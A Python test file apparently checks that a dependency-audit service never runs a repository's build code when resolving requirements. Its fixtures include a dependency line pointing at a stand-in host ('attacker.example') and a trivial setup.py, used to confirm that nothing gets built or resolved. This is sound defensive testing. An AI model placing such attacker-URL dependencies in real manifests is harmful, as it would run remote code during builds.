"""A Python dependency audit never runs the repository's build code.

Without a lock file the audit resolves the manifest. The safe resolver,
`uv pip compile --no-build`, was never in the server image, so every such
audit fell back to `pip-audit -r requirements.txt` or `pip-audit .`, and pip
resolves by preparing metadata: it builds a source distribution, running the
repository's own `setup.py` or build backend, or one a requirement points at
by URL, inside the API process with the API's secrets.

Now, without uv, only the exactly pinned lines are audited (`--no-deps
--disable-pip`, no resolution) and the rest is reported as unchecked; uv runs
with `--no-build --no-config`; and the image carries uv.
"""

from __future__ import annotations

import json
from pathlib import Path

from src.deps import native
from src.deps.native import TOOL_MISSING, CmdResult, audit_repo

ROOT = Path(__file__).resolve().parents[2]
EMPTY = json.dumps({"dependencies": []})


def _recording_runner(calls: list[list[str]], *, uv: bool):
    def runner(cmd, cwd, timeout):
        calls.append(list(cmd))
        if cmd[0] == "uv":
            if not uv:
                return CmdResult(False, -1, "", "", "uv is not installed", TOOL_MISSING)
            return CmdResult(True, 0, "requests==2.0.0\n", "")
        if cmd[0] == "pip-audit":
            return CmdResult(True, 0, EMPTY, "")
        return CmdResult(False, -1, "", "", f"{cmd[0]} is not installed", TOOL_MISSING)
    return runner


def _pip_runs_that_resolve(calls: list[list[str]]) -> list[list[str]]:
    return [c for c in calls if c[0] == "pip-audit" and "--disable-pip" not in c]


def test_without_uv_a_requirements_file_is_never_resolved_with_pip(tmp_path):
    (tmp_path / "requirements.txt").write_text(
        "evilpkg @ https://attacker.example/evilpkg-1.0.tar.gz\nrequests>=2\nurllib3==1.26.0\n")
    calls: list[list[str]] = []
    result = audit_repo(tmp_path, declared=[], runner=_recording_runner(calls, uv=False))
    assert _pip_runs_that_resolve(calls) == [], calls
    py = [c for c in result.checks if c.ecosystem == "PyPI"]
    assert py and py[0].status == "partial" and "pinned" in py[0].reason


def test_without_uv_a_project_is_never_built(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\nversion = "1"\ndependencies = ["evilpkg @ '
        'https://attacker.example/evilpkg-1.0.tar.gz"]\n')
    (tmp_path / "setup.py").write_text("raise SystemExit('built')\n")
    calls: list[list[str]] = []
    result = audit_repo(tmp_path, declared=[], runner=_recording_runner(calls, uv=False))
    assert not any(c[0] == "pip-audit" for c in calls), calls
    assert [c.status for c in result.checks if c.ecosystem == "PyPI"] == ["not_checked"]


def test_uv_resolves_without_building_and_without_the_repositorys_config(tmp_path):
    (tmp_path / "requirements.txt").write_text("requests>=2\n")
    calls: list[list[str]] = []
    audit_repo(tmp_path, declared=[], runner=_recording_runner(calls, uv=True))
    uv = next(c for c in calls if c[0] == "uv")
    assert "--no-build" in uv and "--no-config" in uv
    assert _pip_runs_that_resolve(calls) == []


def test_the_server_image_carries_uv():
    dockerfile = (ROOT / "Dockerfile").read_text()
    runtime = dockerfile[dockerfile.index("AS runtime"):]
    assert "COPY --from=builder /usr/local/bin/uv /usr/local/bin/uv" in runtime


def test_the_note_says_why_only_pinned_lines_were_audited():
    assert "build code" in native.UV_MISSING_NOTE
